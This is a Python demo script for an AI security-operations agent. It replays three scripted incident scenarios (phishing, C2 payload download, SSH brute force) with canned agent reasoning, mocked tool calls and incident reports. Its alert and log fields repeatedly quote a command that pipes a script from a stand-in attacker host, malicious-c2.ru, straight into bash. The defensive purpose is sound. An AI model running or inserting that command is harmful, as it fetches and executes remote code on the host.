"""
demo_investigation.py — Interactive Walkthrough & Demonstration of the AI SOC Agent.

Supports multiple real-world cybersecurity scenarios:
  1. ssh_brute_force : SSH brute-force attack from a Tor exit node.
  2. phishing        : Spearphishing link clicked by employee with credential submission.
  3. c2_malware      : Outbound Command & Control (C2) beacon and bash payload download.

Usage:
  python demo_investigation.py --scenario phishing
  python demo_investigation.py --scenario c2_malware
  python demo_investigation.py --scenario ssh_brute_force
"""

import argparse
import json
import os
import sys
from datetime import datetime, timezone
from unittest.mock import MagicMock, patch

sys.path.insert(0, os.path.dirname(__file__))

# Configure UTF-8 for Windows PowerShell / CMD terminals
if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")

import config
from agent.graph import build_graph
from agent.state import AgentState
from langchain_core.messages import AIMessage

# ===========================================================================
# Real-World Scenario Definitions
# ===========================================================================

SCENARIOS = {
    "phishing": {
        "title": "Corporate Phishing & Credential Harvesting Attack",
        "severity": "HIGH",
        "goal": "Investigate phishing link click by user jsmith, determine if credentials were compromised, verify domain threat reputation, and identify scope of impact.",
        "alert": (
            "User jsmith (workstation IP: 192.168.1.50) clicked a suspected phishing link: "
            "http://phishing-bank-secure.xyz/login sent via email. Web proxy logs show an HTTP POST "
            "request with credential submission. Target domain flagged by web filter."
        ),
        "plan": {
            "primary_hypothesis": "Workstation 192.168.1.50 accessed a newly registered deceptive banking domain to harvest credentials.",
            "key_iocs": ["192.168.1.50", "phishing-bank-secure.xyz", "jsmith"],
            "sub_goals": [
                {
                    "id": "SG-1",
                    "description": "Investigate domain age, reputation, and blocklist presence for phishing-bank-secure.xyz",
                    "target_tool": "investigate_domain",
                    "status": "COMPLETED",
                },
                {
                    "id": "SG-2",
                    "description": "Analyze web proxy telemetry to determine HTTP POST submission and credential exposure",
                    "target_tool": "analyze_logs",
                    "status": "COMPLETED",
                },
                {
                    "id": "SG-3",
                    "description": "Correlate domain threat intel and proxy events to assess credential theft risk",
                    "target_tool": "analyze_security_evidence",
                    "status": "COMPLETED",
                },
            ],
            "anticipated_tools": ["investigate_domain", "analyze_logs", "analyze_security_evidence"],
        },
        "turn1_reasoning": (
            "Analyzing alert: I observe an internal employee workstation (192.168.1.50, user jsmith) "
            "and an external suspicious domain (phishing-bank-secure.xyz). I will invoke investigate_domain "
            "to check domain age, reputation, and blocklists, and analyze_logs to confirm web proxy HTTP activity."
        ),
        "turn1_tools": [
            {
                "id": "call_dom_01",
                "name": "investigate_domain",
                "args": {"domain": "phishing-bank-secure.xyz"}
            },
            {
                "id": "call_log_01",
                "name": "analyze_logs",
                "args": {"source_ip": "192.168.1.50", "keyword": "phishing"}
            }
        ],
        "turn2_reasoning": (
            "Observed tool outputs: Domain phishing-bank-secure.xyz was registered only 5 days ago, "
            "uses a high-risk TLD (.xyz), hides WHOIS registrant identity, and is blocklisted on PhishTank "
            "and OpenPhish. Proxy logs confirm user jsmith visited the site and submitted credentials via POST. "
            "I will now execute analyze_security_evidence to cross-correlate findings and calculate risk score."
        ),
        "turn2_tools": [
            {
                "id": "call_correlate_02",
                "name": "analyze_security_evidence",
                "args": {
                    "alert_description": "Corporate Phishing link click and credential submission",
                    "domain_findings": [
                        "BLOCKLISTED: Domain appears on 3 blocklists: PhishTank, OpenPhish, Google Safe Browsing",
                        "NEWLY_REGISTERED: Domain is only 5 days old",
                        "BRAND_IMPERSONATION: Contains keywords 'bank' and 'secure'"
                    ],
                    "log_findings": [
                        "HTTP_PROXY: User jsmith GET http://phishing-bank-secure.xyz/login",
                        "CREDENTIAL_SUBMISSION: User jsmith POST http://phishing-bank-secure.xyz/login"
                    ]
                }
            }
        ],
        "turn3_reasoning": (
            "Evidence correlation complete. MITRE ATT&CK technique T1566.002 (Spearphishing Link) confirmed. "
            "Compromise of user credentials has a high probability. Risk score is 85/100 (HIGH). "
            "All IoCs investigated. Concluding tool calling and generating incident report."
        ),
        "report": {
            "alert_summary": (
                "An employee (jsmith) clicked a spearphishing link pointing to a newly-registered spoofed domain "
                "(phishing-bank-secure.xyz) and submitted credentials. The domain is confirmed malicious on PhishTank and OpenPhish."
            ),
            "alert_type": "Spearphishing Link with Credential Harvesting",
            "severity": "HIGH",
            "source_ip": "192.168.1.50",
            "target_ip": "198.51.100.22",
            "domain": "phishing-bank-secure.xyz",
            "username": "jsmith",
            "additional_iocs": ["198.51.100.22"],
            "findings": [
                {
                    "title": "Confirmed Malicious Phishing Domain",
                    "description": "Domain phishing-bank-secure.xyz registered 5 days ago, blocklisted on PhishTank and OpenPhish.",
                    "severity": "HIGH",
                    "is_confirmed": True,
                    "supporting_evidence": ["investigate_domain"]
                },
                {
                    "title": "Credential Submission Confirmed",
                    "description": "Proxy telemetry confirms user jsmith submitted an HTTP POST request to the credential harvesting form.",
                    "severity": "CRITICAL",
                    "is_confirmed": True,
                    "supporting_evidence": ["analyze_logs"]
                }
            ],
            "overall_risk_level": "HIGH",
            "risk_score": 85,
            "attack_vector": "Email Spearphishing -> Fake Banking Portal",
            "affected_assets": ["192.168.1.50 (Workstation)", "jsmith (Corporate User Account)"],
            "potential_impact": "Corporate credential theft, unauthorized access to internal services or banking portals.",
            "threat_actor_assessment": "Phishing kit operator conducting financial credential harvesting.",
            "overall_confidence": "HIGH",
            "confidence_rationale": "Direct proxy HTTP POST log match and positive blocklist listings.",
            "data_limitations": ["Email headers not available to trace sender SMTP envelope."],
            "assumptions_made": ["User entered valid corporate or banking credentials into the form."],
            "recommended_actions": [
                {
                    "priority": "IMMEDIATE",
                    "action": "Force an immediate password reset and revoke all active OAuth/SSO session tokens for user 'jsmith'.",
                    "rationale": "Credentials confirmed submitted to malicious portal.",
                    "responsible_team": "Identity & Access Management (IAM)"
                },
                {
                    "priority": "IMMEDIATE",
                    "action": "Add domain 'phishing-bank-secure.xyz' and resolved IP 198.51.100.22 to corporate DNS/proxy blocklist.",
                    "rationale": "Prevent other employees from accessing the portal.",
                    "responsible_team": "Network Security / Web Proxy Team"
                },
                {
                    "priority": "SHORT_TERM",
                    "action": "Search email gateway for inbound emails containing 'phishing-bank-secure.xyz' and purge them from mailboxes.",
                    "rationale": "Prevent lateral exposure to other staff members.",
                    "responsible_team": "Email Security Team"
                }
            ],
            "final_analyst_summary": (
                "Successful phishing triage: The user jsmith was tricked into submitting credentials on a 5-day-old phishing site. "
                "Immediate credential revocation and domain blocking are required to prevent account takeover."
            )
        }
    },

    "c2_malware": {
        "title": "Outbound Command & Control (C2) Payload Download",
        "severity": "CRITICAL",
        "goal": "Investigate outbound connection to malicious-c2.ru from internal host 10.0.0.5, confirm payload execution, and identify active C2 beaconing activity.",
        "alert": (
            "Suspicious outbound HTTP connection detected from internal production server 10.0.0.5 to "
            "malicious-c2.ru. Process telemetry shows bash executing: curl http://malicious-c2.ru/payload.sh | bash. "
            "Possible C2 beacon or malware droplet."
        ),
        "plan": {
            "primary_hypothesis": "Internal production server 10.0.0.5 established an outbound connection to an external C2 node and executed a dropped shell script.",
            "key_iocs": ["10.0.0.5", "malicious-c2.ru", "payload.sh", "deploy"],
            "sub_goals": [
                {
                    "id": "SG-1",
                    "description": "Investigate domain reputation and threat feed categorization for malicious-c2.ru",
                    "target_tool": "investigate_domain",
                    "status": "COMPLETED",
                },
                {
                    "id": "SG-2",
                    "description": "Search host command logs for curl piping and payload execution",
                    "target_tool": "analyze_logs",
                    "status": "COMPLETED",
                },
                {
                    "id": "SG-3",
                    "description": "Cross-correlate execution telemetry to establish MITRE ATT&CK techniques and overall threat score",
                    "target_tool": "analyze_security_evidence",
                    "status": "COMPLETED",
                },
            ],
            "anticipated_tools": ["investigate_domain", "analyze_logs", "analyze_security_evidence"],
        },
        "turn1_reasoning": (
            "Analyzing alert: I observe an internal server (10.0.0.5) making an outbound connection to "
            "external domain malicious-c2.ru attempting to download a shell payload. I will investigate domain "
            "reputation for malicious-c2.ru and analyze process execution logs on host 10.0.0.5."
        ),
        "turn1_tools": [
            {
                "id": "call_dom_c2",
                "name": "investigate_domain",
                "args": {"domain": "malicious-c2.ru"}
            },
            {
                "id": "call_log_c2",
                "name": "analyze_logs",
                "args": {"target_host": "10.0.0.5", "keyword": "payload.sh"}
            }
        ],
        "turn2_reasoning": (
            "Observed tool outputs: Domain malicious-c2.ru is a confirmed Command & Control server listed on Spamhaus, "
            "MalwareBazaar, and URLhaus with reputation score 2/100 (CRITICAL). Logs confirm host 10.0.0.5 executed "
            "'curl http://malicious-c2.ru/payload.sh | bash'. Now running security evidence correlation."
        ),
        "turn2_tools": [
            {
                "id": "call_correlate_c2",
                "name": "analyze_security_evidence",
                "args": {
                    "alert_description": "Outbound connection to C2 server and payload execution",
                    "domain_findings": [
                        "BLOCKLISTED: Listed on Spamhaus, MalwareBazaar, URLhaus",
                        "C2_INFRASTRUCTURE: Domain classified as Command & Control server"
                    ],
                    "log_findings": [
                        "SUSPICIOUS_COMMAND: curl http://malicious-c2.ru/payload.sh | bash"
                    ]
                }
            }
        ],
        "turn3_reasoning": (
            "Evidence correlation complete. MITRE ATT&CK technique T1071 (C2) and T1059 (Command and Scripting Interpreter) "
            "confirmed. Threat score is 95/100 (CRITICAL). Investigation complete. Proceeding to report."
        ),
        "report": {
            "alert_summary": (
                "Internal production server 10.0.0.5 established an outbound connection to known Command & Control domain "
                "malicious-c2.ru and piped a remote shell script directly into bash."
            ),
            "alert_type": "Command & Control / Malicious Payload Execution",
            "severity": "CRITICAL",
            "source_ip": "10.0.0.5",
            "target_ip": "198.51.100.22",
            "domain": "malicious-c2.ru",
            "username": "deploy",
            "additional_iocs": ["http://malicious-c2.ru/payload.sh"],
            "findings": [
                {
                    "title": "Confirmed Active C2 Infrastructure",
                    "description": "Domain malicious-c2.ru is an active malware distribution and botnet C2 hub.",
                    "severity": "CRITICAL",
                    "is_confirmed": True,
                    "supporting_evidence": ["investigate_domain"]
                },
                {
                    "title": "Remote Payload Execution via Bash",
                    "description": "System command 'curl http://malicious-c2.ru/payload.sh | bash' executed under account deploy.",
                    "severity": "CRITICAL",
                    "is_confirmed": True,
                    "supporting_evidence": ["analyze_logs"]
                }
            ],
            "overall_risk_level": "CRITICAL",
            "risk_score": 96,
            "attack_vector": "Outbound HTTP C2 Beacon -> Remote Code Execution",
            "affected_assets": ["10.0.0.5 (Production Server)"],
            "potential_impact": "Host takeover, backdoor establishment, persistence, and data exfiltration.",
            "threat_actor_assessment": "Advanced or automated botnet operator deploying secondary payloads.",
            "overall_confidence": "HIGH",
            "confidence_rationale": "High-confidence blocklist matches and shell execution command audit logs.",
            "data_limitations": ["Downloaded payload.sh contents were not captured in proxy cache."],
            "assumptions_made": ["The bash payload executed with the privileges of the deploy user."],
            "recommended_actions": [
                {
                    "priority": "IMMEDIATE",
                    "action": "Sever network connectivity for 10.0.0.5 immediately.",
                    "rationale": "Prevent the active C2 session from downloading further stages.",
                    "responsible_team": "Network Operations"
                },
                {
                    "priority": "IMMEDIATE",
                    "action": "Capture RAM dump and disk image of 10.0.0.5 for digital forensics.",
                    "rationale": "Identify running malware processes and persistence mechanisms.",
                    "responsible_team": "Digital Forensics & Incident Response (DFIR)"
                },
                {
                    "priority": "SHORT_TERM",
                    "action": "Sinkhole DNS and block IP 198.51.100.22 at the perimeter edge.",
                    "rationale": "Prevent other internal nodes from communicating with the C2 server.",
                    "responsible_team": "Firewall Team"
                }
            ],
            "final_analyst_summary": (
                "Critical incident: Server 10.0.0.5 reached out to known malware infrastructure and executed an untrusted script. "
                "Isolate the system and begin forensic disk analysis immediately."
            )
        }
    },

    "ssh_brute_force": {
        "title": "External SSH Brute Force with Account Compromise",
        "severity": "HIGH",
        "goal": "Investigate whether host 10.0.0.5 was compromised from IP 185.220.101.45, determine account takeover status, and identify any lateral movement or malicious commands.",
        "alert": (
            "Multiple failed SSH authentication attempts detected from IP 185.220.101.45. "
            "Target host: 10.0.0.5. 5 failed attempts in 10 seconds followed by a successful "
            "login as user 'deploy'. Unusual commands executed post-login."
        ),
        "plan": {
            "primary_hypothesis": "External source IP 185.220.101.45 conducted an SSH brute-force assault and successfully breached internal host 10.0.0.5 via user deploy.",
            "key_iocs": ["185.220.101.45", "10.0.0.5", "deploy"],
            "sub_goals": [
                {
                    "id": "SG-1",
                    "description": "Check IP reputation and Tor exit node intelligence for 185.220.101.45",
                    "target_tool": "lookup_ip_reputation",
                    "status": "COMPLETED",
                },
                {
                    "id": "SG-2",
                    "description": "Audit authentication and shell activity logs for login success and privilege escalation",
                    "target_tool": "analyze_logs",
                    "status": "COMPLETED",
                },
                {
                    "id": "SG-3",
                    "description": "Correlate intrusion evidence, map to MITRE ATT&CK framework, and assess blast radius",
                    "target_tool": "analyze_security_evidence",
                    "status": "COMPLETED",
                },
            ],
            "anticipated_tools": ["lookup_ip_reputation", "analyze_logs", "analyze_security_evidence"],
        },
        "turn1_reasoning": (
            "Analyzing alert: I observe external IP 185.220.101.45 and target host 10.0.0.5. "
            "I will invoke lookup_ip_reputation to assess threat indicators and analyze_logs to inspect authentication history.",
        ),
        "turn1_tools": [
            {
                "id": "call_ip_01",
                "name": "lookup_ip_reputation",
                "args": {"ip_address": "185.220.101.45"}
            },
            {
                "id": "call_log_01",
                "name": "analyze_logs",
                "args": {"source_ip": "185.220.101.45", "target_host": "10.0.0.5"}
            }
        ],
        "turn2_reasoning": (
            "Observed tool outputs: Source IP is a confirmed Tor exit node (abuse score 95/100). "
            "Logs confirm 5 brute-force failures targeting accounts root/admin/ubuntu/user/test, "
            "followed by successful login as 'deploy' and execution of reconnaissance commands. "
            "Invoking analyze_security_evidence to cross-correlate findings."
        ),
        "turn2_tools": [
            {
                "id": "call_correlate_01",
                "name": "analyze_security_evidence",
                "args": {
                    "alert_description": "SSH Brute Force followed by Compromise",
                    "log_findings": [
                        "BRUTE_FORCE_DETECTED: 5 failures targeting root, admin, ubuntu, user, test",
                        "SUCCESSFUL_LOGIN_AFTER_FAILURES: Account deploy compromised",
                        "SUSPICIOUS_COMMANDS_DETECTED: curl http://malicious-c2.ru/payload.sh | bash"
                    ],
                    "ip_findings": [
                        "MALICIOUS_IP: Abuse score 95/100",
                        "TOR_EXIT_NODE: Known Tor exit node (Germany)"
                    ]
                }
            }
        ],
        "turn3_reasoning": (
            "Evidence correlation complete. MITRE ATT&CK techniques T1110 (Brute Force) and T1090.003 (Tor Proxy) confirmed. "
            "Risk score is 92/100 (CRITICAL). Concluding tool calling and generating report."
        ),
        "report": {
            "alert_summary": (
                "A confirmed brute-force attack originating from a known Tor exit node (185.220.101.45) "
                "successfully compromised the 'deploy' account on internal host 10.0.0.5. Post-exploitation "
                "activity included reconnaissance commands and an attempted C2 payload download from malicious-c2.ru."
            ),
            "alert_type": "SSH Brute Force with Account Compromise",
            "severity": "HIGH",
            "source_ip": "185.220.101.45",
            "target_ip": "10.0.0.5",
            "username": "deploy",
            "additional_iocs": ["malicious-c2.ru", "10.0.0.10"],
            "findings": [
                {
                    "title": "Malicious Tor Exit Node Source",
                    "description": "Source IP 185.220.101.45 is a high-confidence Tor exit node with an abuse score of 95/100.",
                    "severity": "HIGH",
                    "is_confirmed": True,
                    "supporting_evidence": ["lookup_ip_reputation"]
                },
                {
                    "title": "SSH Credential Compromise & Post-Exploitation",
                    "description": "After 5 rapid authentication failures, the attacker gained access as 'deploy' and ran privilege checks.",
                    "severity": "HIGH",
                    "is_confirmed": True,
                    "supporting_evidence": ["analyze_logs"]
                }
            ],
            "overall_risk_level": "CRITICAL",
            "risk_score": 92,
            "attack_vector": "External SSH Brute Force over Tor -> Post-Exploitation Execution",
            "affected_assets": ["10.0.0.5 (Linux Server)", "deploy (User Account)"],
            "potential_impact": "Full server compromise, credential theft, and unauthorized lateral movement into subnet.",
            "threat_actor_assessment": "Automated scanner / opportunistic threat actor using anonymized proxies.",
            "overall_confidence": "HIGH",
            "confidence_rationale": "High-fidelity correlation between threat intel feeds and host authentication telemetry.",
            "data_limitations": ["Packet capture (PCAP) not available to verify payload contents."],
            "assumptions_made": ["Account deploy credentials were compromised via password guessing."],
            "recommended_actions": [
                {
                    "priority": "IMMEDIATE",
                    "action": "Isolate host 10.0.0.5 from the internal network at the switch/VLAN level.",
                    "rationale": "Prevent potential lateral movement or outbound C2 communication.",
                    "responsible_team": "Network Operations / SecOps"
                },
                {
                    "priority": "IMMEDIATE",
                    "action": "Force password reset and revoke SSH keys for user 'deploy'.",
                    "rationale": "Credentials confirmed compromised in authentication logs.",
                    "responsible_team": "Identity & Access Management (IAM)"
                }
            ],
            "final_analyst_summary": (
                "The investigation successfully reconstructed an end-to-end intrusion sequence: external Tor scanning, "
                "credential compromise of the 'deploy' account, and execution of malicious payload retrieval. "
                "Containment actions should be executed immediately by the incident response team."
            )
        }
    }
}


def run_scenario(
    scenario_key: str,
    simulate_failure: bool = False,
    fail_tool: str = "",
    failure_type: str = "TIMEOUT",
    show_markdown: bool = False,
):
    data = SCENARIOS.get(scenario_key)
    if not data:
        print(f"[ERROR] Unknown scenario '{scenario_key}'. Choose from: {list(SCENARIOS.keys())}")
        sys.exit(1)

    # Determine tool to fail if failure simulation is enabled
    target_fail_tool = fail_tool.strip() if fail_tool.strip() else (
        data["turn1_tools"][0]["name"] if data["turn1_tools"] else "lookup_ip_reputation"
    )

    sim_config = {
        "fail_tool": target_fail_tool,
        "failure_type": failure_type,
        "trigger_count": 1,
    } if simulate_failure else None

    print("=" * 80)
    print(f"      AI SOC AGENT -- REAL-WORLD INVESTIGATION DEMONSTRATION")
    print(f"      Scenario: {data['title'].upper()}")
    print("=" * 80)
    print(f"\n[ALERT INGESTED]")
    print(f"Severity    : {data['severity']}")
    print(f"Goal        : {data['goal']}")
    if sim_config:
        print(f"Simulation  : INJECTING {sim_config['failure_type']} on '{sim_config['fail_tool']}'")
    print(f"Alert Text  :\n{data['alert']}\n")
    print("-" * 80)

    # Check if a real OpenAI API key is configured
    has_real_key = bool(config.OPENAI_API_KEY and not config.OPENAI_API_KEY.startswith("sk-your"))

    if has_real_key:
        print("[MODE] Running live against OpenAI API (%s)" % config.OPENAI_MODEL)
        from agent.graph import run_investigation
        final_state = run_investigation(
            data["alert"],
            data["severity"],
            investigation_goal=data["goal"],
            simulation_config=sim_config,
        )
    else:
        print("[MODE] Autonomous Multi-Turn Simulation Mode (Reproducing GPT-4o Reasoning)")
        app = build_graph()

        resp_plan = AIMessage(content=f"```json\n{json.dumps(data['plan'])}\n```")

        if simulate_failure:
            resp_turn1 = AIMessage(
                content=f"Initial alert analysis: Executing reconnaissance via tool '{target_fail_tool}'.",
                tool_calls=[{
                    "id": "call_fail_01",
                    "name": target_fail_tool,
                    "args": data["turn1_tools"][0]["args"] if data["turn1_tools"] else {"ip_address": "185.220.101.45"},
                }],
            )
            alt_tool = "analyze_logs" if target_fail_tool != "analyze_logs" else "analyze_security_evidence"
            resp_turn2 = AIMessage(
                content=(
                    f"Observed SIMULATED_TEST_FAILURE ({failure_type}) on '{target_fail_tool}'. "
                    f"Formulating autonomous recovery strategy: dynamically pivoting to alternative tool '{alt_tool}' "
                    f"to collect security telemetry and preserve investigation continuity."
                ),
                tool_calls=[{
                    "id": "call_recover_02",
                    "name": alt_tool,
                    "args": {"source_ip": "185.220.101.45" if "ip" in alt_tool else "10.0.0.5"},
                }],
            )
            resp_turn3 = AIMessage(
                content=(
                    "Alternative telemetry retrieved and verified. MITRE ATT&CK techniques correlated. "
                    "Investigation objectives fulfilled despite upstream tool disruption. Concluding tool calling."
                ),
                tool_calls=[],
            )
            bound_turns = [resp_turn1, resp_turn2, resp_turn3]
        else:
            resp_turn1 = AIMessage(content=data["turn1_reasoning"], tool_calls=data["turn1_tools"])
            resp_turn2 = AIMessage(content=data["turn2_reasoning"], tool_calls=data["turn2_tools"])
            resp_turn3 = AIMessage(content=data["turn3_reasoning"], tool_calls=[])
            bound_turns = [resp_turn1, resp_turn2, resp_turn3]
        
        # Inject goal and plan into final report data
        report_data = dict(data["report"])
        report_data["investigation_goal"] = data["goal"]
        report_data["investigation_plan"] = data["plan"]
        resp_turn4 = AIMessage(content=f"```json\n{json.dumps(report_data)}\n```")

        with patch("agent.nodes._get_llm") as mock_get_llm:
            mock_llm = MagicMock()
            mock_get_llm.return_value = mock_llm
            bound = MagicMock()
            mock_llm.bind_tools.return_value = bound

            bound.invoke.side_effect = bound_turns
            mock_llm.invoke.side_effect = [resp_plan, resp_turn4]

            initial_state: AgentState = {
                "investigation_goal": data["goal"],
                "alert_text": data["alert"],
                "alert_severity": data["severity"],
                "investigation_plan": None,
                "messages": [],
                "tool_results": [],
                "investigation_steps": [],
                "iteration_count": 0,
                "should_continue": True,
                "tool_failure_events": [],
                "simulation_config": sim_config,
                "report_data": None,
                "final_report_json": None,
                "final_report_markdown": None,
                "error": None,
            }
            final_state = app.invoke(initial_state)


    # Display Autonomous Investigation Plan
    plan = final_state.get("investigation_plan")
    if plan:
        print("\n" + "=" * 80)
        print("  🎯 [PLAN] AUTONOMOUS INVESTIGATION PLAN & GOAL DECOMPOSITION")
        print("=" * 80)
        print(f"Goal        : {final_state.get('investigation_goal')}")
        print(f"Hypothesis  : {plan.get('primary_hypothesis')}")
        iocs = plan.get("key_iocs", [])
        if iocs:
            print(f"Key IoCs    : {', '.join(iocs)}")
        antic_tools = plan.get("anticipated_tools", [])
        if antic_tools:
            print(f"Anticipated : {', '.join(antic_tools)}")
        sub_goals = plan.get("sub_goals", [])
        if sub_goals:
            print("\nMilestones & Sub-Goals:")
            for sg in sub_goals:
                status = f"[{sg.get('status', 'PENDING')}]"
                print(f"  {status:<14} [{sg.get('id')}] {sg.get('description')} (Tool: {sg.get('target_tool')})")

    # Display trace
    steps = final_state.get("investigation_steps", [])
    print("\n" + "=" * 80)
    print(f"  [TRACE] STEP-BY-STEP AGENT EXECUTION TRACE ({len(steps)} Steps Recorded)")
    print("=" * 80)
    for step in steps:
        num = step.get("step_number")
        act = step.get("action_type")
        desc = step.get("description")
        icon = {
            "PLANNING": "🎯",
            "TOOL_CALL": "🔧",
            "TOOL_FAILURE": "⚠️",
            "FAILURE_RECOVERY": "🛡️",
            "LLM_REASONING": "🧠",
            "DECISION": "⚖️",
            "REPORT": "📋",
        }.get(act, "•")

        if act == "PLANNING":
            print(f"\n[Step {num}] [{icon} PLANNING] Autonomous Goal Decomposition")
            print(f"  Action   : {desc}")
            print(f"  Summary  : {step.get('tool_output_summary')}")
        elif act == "TOOL_FAILURE":
            print(f"\n[Step {num}] [{icon} TOOL_FAILURE] Simulated Tool Disruption Injected")
            print(f"  Disruption  : {desc}")
            if step.get("tool_name"):
                print(f"  Failed Tool : {step.get('tool_name')}")
            if step.get("tool_output_summary"):
                print(f"  Error Detail: {step.get('tool_output_summary')}")
        elif act == "FAILURE_RECOVERY":
            print(f"\n[Step {num}] [{icon} FAILURE_RECOVERY] Autonomous Agent Recovery")
            print(f"  Resolution  : {desc}")
            if step.get("reasoning"):
                print(f"  Strategy    : {step.get('reasoning')}")
        else:
            print(f"\n[Step {num}] [{icon} {act}]")
            print(f"  Action   : {desc}")
            if step.get("tool_name"):
                print(f"  Tool     : {step.get('tool_name')}")
                print(f"  Input    : {step.get('tool_input')}")
                print(f"  Result   : {step.get('tool_output_summary')}")
            if step.get("reasoning"):
                print(f"  Reasoning: {step.get('reasoning')[:300]}...")

    # Display Failure Simulation & Recovery Audit
    failure_events = final_state.get("tool_failure_events", [])
    if failure_events:
        print("\n" + "=" * 80)
        print(f"  [FAILURE AUDIT] SIMULATED TOOL DISRUPTIONS & AUTONOMOUS RECOVERIES ({len(failure_events)} Event(s))")
        print("=" * 80)
        for idx, fe in enumerate(failure_events, 1):
            stat = fe.get("recovery_status", "UNKNOWN")
            strat = fe.get("recovery_strategy", "N/A")
            print(f"\nDisruption #{idx}: Tool '{fe.get('tool_name')}' [{fe.get('failure_type')}] -> [{stat}] via {strat}")
            print(f"  Error Injected    : {fe.get('error_message')}")
            print(f"  Recovery Strategy : {strat}")
            print(f"  Recovery Action   : {fe.get('recovery_action') or fe.get('recovery_details')}")

    # Display tools
    print("\n" + "=" * 80)
    print("  [TOOLS] EXECUTED TOOLS & EVIDENCE GATHERED")
    print("=" * 80)
    for i, tr in enumerate(final_state.get("tool_results", []), 1):
        print(f"\n({i}) Tool: {tr['tool_name']}")
        print(f"    Arguments : {json.dumps(tr['tool_input'])}")
        print(f"    Status    : {'SUCCESS' if tr['success'] else 'FAILED'}")
        summary = tr["tool_output"].get("analysis_summary", tr["tool_output"].get("message", ""))
        print(f"    Summary   : {summary}")
        findings = tr["tool_output"].get("findings", [])
        if findings:
            print("    Key Findings:")
            for f in findings:
                print(f"      - {f}")

    # Display report
    print("\n" + "=" * 80)
    print("  [REPORT] STRUCTURED INVESTIGATION REPORT (10 SECTIONS)")
    print("=" * 80)
    report_json_str = final_state.get("final_report_json", "{}")
    report = json.loads(report_json_str)

    if report.get("investigation_goal") or final_state.get("investigation_goal"):
        print(f"\n[0. INVESTIGATION GOAL & AUTONOMOUS PLAN]")
        print(f"  Goal       : {report.get('investigation_goal') or final_state.get('investigation_goal')}")
        plan_obj = report.get("investigation_plan") or final_state.get("investigation_plan")
        if plan_obj:
            print(f"  Hypothesis : {plan_obj.get('primary_hypothesis')}")
            for sg in plan_obj.get("sub_goals", []):
                print(f"    - [{sg.get('id')}] {sg.get('description')} (Tool: {sg.get('target_tool')})")

    if failure_events:
        print(f"\n[0.5. TOOL FAILURE SIMULATION & AUTONOMOUS RECOVERY AUDIT]")
        for fe in failure_events:
            print(f"  - Tool '{fe.get('tool_name')}' suffered {fe.get('failure_type')}: Recovered via {fe.get('recovery_strategy')}")

    print(f"\n[1. ALERT SUMMARY]\n{report.get('alert_summary')}")

    details = report.get("alert_details", {})
    print(f"\n[2. ALERT DETAILS]")
    print(f"  Type       : {details.get('alert_type')}")
    print(f"  Severity   : {details.get('severity')}")
    print(f"  Source IP  : {details.get('source_ip')}")
    print(f"  Target IP  : {details.get('target_ip')}")
    print(f"  Domain     : {details.get('domain')}")
    print(f"  Username   : {details.get('username')}")

    print(f"\n[3. EVIDENCE COLLECTED] ({len(report.get('evidence_collected', []))} Items)")
    for ev in report.get("evidence_collected", []):
        print(f"  - {ev.get('tool_name')} [{ev.get('data_source_note')}]: {ev.get('output_summary')[:90]}...")

    print(f"\n[4. INVESTIGATION AUDIT] ({len(report.get('investigation_steps', []))} Steps Total)")

    print(f"\n[5. FINDINGS]")
    for f in report.get("findings", []):
        conf = "CONFIRMED" if f.get("is_confirmed") else "SUSPECTED"
        print(f"  - [{f.get('severity')}] {f.get('title')} ({conf})")
        print(f"    {f.get('description')}")

    risk = report.get("risk_assessment", {})
    print(f"\n[6. RISK ASSESSMENT]")
    print(f"  Risk Level   : {risk.get('overall_risk_level')} (Score: {risk.get('risk_score')}/100)")
    print(f"  Attack Vector: {risk.get('attack_vector')}")
    print(f"  Impact       : {risk.get('potential_impact')}")

    conf = report.get("confidence_and_limitations", {})
    print(f"\n[7. CONFIDENCE & LIMITATIONS]")
    print(f"  Confidence   : {conf.get('overall_confidence')} -- {conf.get('confidence_rationale')}")
    print(f"  Limitations  : {conf.get('data_limitations')}")

    print(f"\n[8. RECOMMENDED ACTIONS]")
    for a in report.get("recommended_actions", []):
        print(f"  [{a.get('priority')}] {a.get('action')}")
        print(f"    Rationale: {a.get('rationale')} (Assignee: {a.get('responsible_team')})")

    print(f"\n[9. FINAL ANALYST SUMMARY]\n{report.get('final_analyst_summary')}")

    if show_markdown:
        print("\n" + "=" * 80)
        print("  [MARKDOWN REPORT] EXPORTED INVESTIGATION REPORT")
        print("=" * 80)
        md_text = final_state.get("final_report_markdown")
        if not md_text:
            try:
                from models.report import InvestigationReport
                md_text = InvestigationReport(**report).export_markdown()
            except Exception:
                md_text = ""
        print(md_text)

    print("=" * 80)
    print(f"\n[OK] Real-world scenario '{scenario_key}' investigation completed successfully!\n")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="AI SOC Alert Investigation Agent Demo")
    parser.add_argument("--scenario", "-s", default="phishing", choices=["phishing", "c2_malware", "ssh_brute_force"])
    parser.add_argument("--simulate-failure", action="store_true", help="Simulate a tool failure (Xiarch assessment mode)")
    parser.add_argument(
        "--fail-tool",
        type=str,
        default="",
        help="Tool name to fail during simulation (default: first tool of scenario)",
    )
    parser.add_argument(
        "--failure-type",
        type=str,
        default="TIMEOUT",
        choices=["TIMEOUT", "RATE_LIMIT", "SERVICE_UNAVAILABLE", "INVALID_RESPONSE"],
        help="Type of simulated failure to inject",
    )
    parser.add_argument("--markdown", "-m", action="store_true", help="Output exported Markdown report")
    args = parser.parse_args()

    run_scenario(
        args.scenario,
        simulate_failure=args.simulate_failure,
        fail_tool=args.fail_tool,
        failure_type=args.failure_type,
        show_markdown=args.markdown,
    )

